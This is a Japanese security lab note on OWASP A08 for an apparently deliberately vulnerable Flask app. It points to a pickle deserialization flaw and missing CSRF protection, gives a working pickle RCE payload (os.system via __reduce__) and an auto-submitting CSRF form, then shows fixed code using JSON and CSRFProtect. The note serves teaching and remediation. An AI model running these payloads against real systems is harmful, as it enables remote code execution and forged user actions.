# A08: Software and Data Integrity Failures（データ整合性の失敗）

## 概要
- **OWASP参照**: https://owasp.org/Top10/A08_2021-Software_and_Data_Integrity_Failures/
- **CWE**: CWE-502 (Deserialization of Untrusted Data), CWE-352 (CSRF)
- **リスクレベル**: Critical (pickle RCE), High (CSRF)

## 脆弱性の場所

### 1. Pickle デシリアライゼーション（RCE可能）
- **ファイル**: `blueprints/profile.py` — `view()`, `edit()`
- **grepパターン**: `grep -n "pickle" blueprints/profile.py`

### 2. CSRF保護なし
- **ファイル**: `blueprints/board.py` — 全POSTルート

## ブラックボックステスト

### Pickle RCE
```python
import pickle, base64, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('id > /tmp/pwned',))

payload = base64.b64encode(pickle.dumps(Exploit())).decode()
# → preferences フィールドに注入
```

### CSRF
```html
<img src="x" onerror="
  var f = document.createElement('form');
  f.method='POST'; f.action='http://target:5000/board/post/new';
  var t=document.createElement('input'); t.name='title'; t.value='CSRF';
  f.appendChild(t);
  var c=document.createElement('input'); c.name='content'; c.value='CSRF attack';
  f.appendChild(c);
  document.body.appendChild(f); f.submit();
">
```

## 修正済みコード

```python
# JSONを使用（pickleの代替）
import json, base64
prefs_serialized = base64.b64encode(json.dumps(prefs).encode()).decode()
preferences = json.loads(base64.b64decode(user['preferences']))

# CSRF保護
from flask_wtf.csrf import CSRFProtect
csrf = CSRFProtect(app)
```

## セキュリティ原則
- **pickle は信頼されていないデータに絶対に使用しない**
- **シリアライゼーションには JSON を使用する**
- **全ての状態変更リクエストにCSRFトークンを使用する**
